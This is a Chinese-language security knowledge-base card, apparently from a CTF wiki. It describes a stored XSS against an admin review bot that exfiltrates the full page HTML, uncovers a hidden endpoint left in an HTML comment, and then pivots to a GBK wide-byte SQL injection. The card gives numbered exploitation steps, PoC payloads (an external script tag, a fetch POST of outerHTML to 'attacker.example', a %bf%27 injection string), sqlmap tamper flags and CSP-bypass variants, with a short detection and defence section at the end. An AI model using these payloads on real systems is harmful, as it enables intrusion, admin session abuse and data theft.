---
id: web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery
title: 存储型 XSS 打审核管理员 bot 读页面源码：从 HTML 注释中的隐藏链接发现未公开查询接口，再转宽字节 SQLi
type: scenario
domain: web
path: web/generic/xss
technique: stored-xss-admin-bot-page-source-hidden-endpoint-discovery
tags:
- xss
- stored-xss
- blind-xss
- admin-bot
- page-source
- hidden-endpoint
- source-disclosure
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1332
  verified_at: '2026-12-16T21:46:18+08:00'
  notes: '已对照原文全文与 18 张图核对：图11 xsspt 页面回传的报名列表源码底部确有 HTML 注释 <!-- <a target="_blank" href="query_aIeMu0FUoVrW0NWPHbN6z4xh.php"> 接口 </a>-->、备注列含 <script src="https://xsspt.com/9NG49v"></script>；图12 响应头 content-type: text/html; charset=gbk；正文“备注只过滤 SQL、XSS 不过滤、xss平台读源码发现接口、宽字节注入、sqlmap --tamper unmagicquotes --hex”与原文一致（原文最终用 --sql-shell 取 flag，卡片写导出库表无误）。该卡为“发现隐藏接口的 XSS 读源码”机制卡，宽字节 SQLi 部分按 skipped 由既有卡覆盖。affected_versions 留空正确。dedup 除自身外 top 候选为其它管理员审核存储型 XSS 卡（related），非同链。卡片无赛事名、无来源 URL。未实测。'
url: /docs/web/generic/xss/web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery/
draft: false
kb_aliases:
- XSS 读页面源码
- 管理员页面 outerHTML 外带
- HTML 注释隐藏接口
- 报名备注存储型 XSS
- 盲打 XSS 发现隐藏 API
- xsspt 页面源码回传
- 管理员视角 HTML 注释泄露接口
---

## 一句话结论

在报名/留言等公开提交处（备注字段只做了一点 SQL 过滤、XSS 完全不过滤）提交存储型 XSS，管理员或审核 bot 打开列表页时脚本执行；利用方式不止偷 Cookie——把 `document.documentElement.outerHTML` 整页源码外带到 XSS 平台，就能读到只有管理员视角才渲染的 HTML 注释，里边的隐藏链接（如 `<!-- <a href="query_xxxx.php">接口</a> -->`）直接暴露未公开查询接口；再对接口测试发现 `charset=gbk`，转宽字节 SQL 注入拿数据。

## 原理

- **存储型盲打管理员**：报名/审核类后台会展示用户提交的备注/昵称；前端或后端只做了 SQL 关键字过滤（甚至没有 XSS 过滤），提交 `<script src=//xss-platform/...></script>` 后，管理员 bot 访问报名列表页即在管理员会话、同源上下文中执行脚本。
- **HTML 注释浏览器不可见但脚本可读**：服务端模板里的 `<!-- <a target="_blank" href="query_....php"> 接口 </a> -->` 不会显示在页面，但存在于 DOM 的 `document.documentElement.outerHTML` 中。开发者常把未上线的接口、调试入口、内部路径放在注释或隐藏元素里，这段内容对页面 JS 完全可读。
- **整页源码外带**：外链 XSS 平台或自建 VPS 的脚本可用 `fetch('//attacker/collect',{method:'POST',body:document.documentElement.outerHTML})`，或 `new Image().src='//attacker/?'+encodeURIComponent(document.documentElement.outerHTML)` 把整页 HTML 发回；平台页面直接显示回传源码，检索 `<!--`、`href`、`action`、`src` 即可找到隐藏接口。同一载体也能一并带走 Cookie/localStorage/CSRF token。
- **后续转注入**：从注释拿到隐藏接口（如 `query_xxx.php?id=1`）直接请求，观察响应头 `Content-Type: text/html; charset=gbk`——GBK 字符集下后端 `addslashes`/单引号转义可被 `%bf%27` 之类的宽字节字符“吃掉”反斜杠，进入宽字节 SQL 注入；sqlmap 用 `--tamper unmagicquotes --hex` 可导出库表。
- **为什么成立**：XSS 在管理员访问的页面上下文中执行，响应的就是我们能看到的全部 HTML；隐藏接口只靠“不放在导航/前端可见处”当安全边界，实际注释里就泄露了。后续的 SQL 注入又源于 GBK 字符集 + 字符串拼接。
- **边界**：若目标设置 CSP `script-src` 白名单/禁止外链，纯外链 `<script src>` 可能被拦；本例报名列表未开 CSP，允许直接外链 XSS 平台。若后台列表页对输入做了 HTML 实体编码，则存储型 XSS 不成立。

## 触发条件

- 存在管理员/审核 bot 会访问的回显点（报名列表、留言、反馈、订单备注等），用户输入未做 HTML 编码。
- 携带隐藏接口/路径线索的页面（HTML 注释、隐藏 `<a>`/`data-*`、JS 配置）是管理员页面或需管理员权限才能看到的。
- 可外带数据（存在外部脚本源或平台；或 CSP 允许外连）。
- 接口存在进一步可测试面（本例响应 `charset=gbk` 的 SQL 注入点）。

## 利用步骤

1. 找到公开可写、后台会展示的输入框（本例报名页的“备注”）；先确认过滤：提交 SQL 关键字只被轻微过滤，而 `<script>` 未被拦截。
2. 在 XSS 平台注册项目（或自建收集端），把 `<script src=//xss-platform/xxxx></script>` 填进备注提交。
3. 等待管理员 bot 访问报名列表页；XSS 脚本执行并把页面源码回传（或平台自带的“获取源码/截图”模块）。必要时附带回传 Cookie 的代码。
4. 在平台查看回传 HTML，搜索 `<!--` 注释、隐藏 `href`/`action`/`src` 与 script 内接口路径，找到隐藏查询接口地址（如 `query_aIeMu0FUoVrW0NWPHbN6z4xh.php`）。
5. 请求该接口（如 `?id=1`），注意响应头 `Content-Type: text/html; charset=gbk`；测试 `1 and 1=2`、单引号等，确定注入类型。
6. 使用宽字节 payload（`%bf%27` 等）闭合引号，UNION 或盲注；sqlmap 跑 `--tamper unmagicquotes --hex` 导出库名、表名、字段和 flag。
7. （可选）在管理员会话中继续利用 XSS 做后台 CSRF/接口调用，扩大战果。

## PoC

```html
<!-- 备注字段提交（外部脚本形式；平台会回传页面源码/可自定义外带代码） -->
<script src="//xss-platform.example/xxxx"></script>
```

```javascript
// 在管理员列表页执行的等价外带代码：回传整页 HTML 以找注释/隐藏接口
fetch('//attacker.example/collect', {
  method: 'POST',
  body: document.documentElement.outerHTML
});
```

回传页面源码中发现的注释（示例形态）：

```html
<!-- <a target="_blank" href="query_xxxxxxxx.php"> 接口 </a>-->
```

后续请求与宽字节注入方向：

```http
GET /somepath/query_xxxxxxxx.php?id=1 HTTP/1.1
Host: target
```

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=gbk
```

`?id=1%bf%27 OR 1=1--+`（宽字节吃掉转义反斜杠后单引号闭合）。

## 变体与关联

- **因字符集命中宽字节**：[[web-generic-sqli-gbk-wide-byte-ctf-ezsql]]（`%bf%27` + UNION + `sqlmap --tamper unmagicquotes`）。
- **存储型/盲打管理员 XSS**：[[web-generic-xss-admin-blind-stored-registration]]（注册字段落库、后台用户列表盲打）、[[web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil]] 等。
- **Bot XSS + 后续注入/提权链**：[[ctf-web-bot-xss-role-gated-debug-sqli-escalation]]。
- **变体来源**：`<!--` 注释、`<script>` 里的前端配置/API base、隐藏 `<a>`/`<form>`、`data-*` 属性、sourcemap/`performance.getEntriesByType('resource')` 都能暴露隐藏接口；读取时优先用 `outerHTML`、`document.scripts`、`document.documentElement.innerHTML`。
- **CSP 边界**：若外链脚本被 CSP 拦，改找同源上传/JSONP/已有白名单 CDN，或走 DNS/图片带外通道；若无法外链，仍可通过 `fetch` 把源码写到可回显的站内位置。

## 检测与防御

- **输出编码**：对备注/昵称/反馈等所有用户输入在 HTML 上下文做实体编码，不能只过滤 SQL 关键字；报名后台等列表页同样要编码。
- **CSP 与 Cookie**：管理后台加严格 CSP（禁任意外链脚本、禁止内联事件）；会话 Cookie 设 HttpOnly/SameSite，降低 XSS 后会话直接失窃的风险（但无法阻止读页面源码）。
- **别把隐藏当防护**：不要在 HTML 注释、隐藏元素、前端 JS 里放未公开接口路径/内部参数；隐藏接口同样要做鉴权、参数化查询（避免本例 GBK 宽字节注入）。
- **最小权限**：审核 bot 的账号权限只限于审核所需；避免管理员会话被 XSS 利用。
- **检测**：监控报名/备注字段里的 `<script`、`onerror`、`javascript:`、外链脚本域；检测管理员浏览器向异常外部域的整页 HTML 外带/大量外连请求；后台页面的异常 CSP 外连告警。
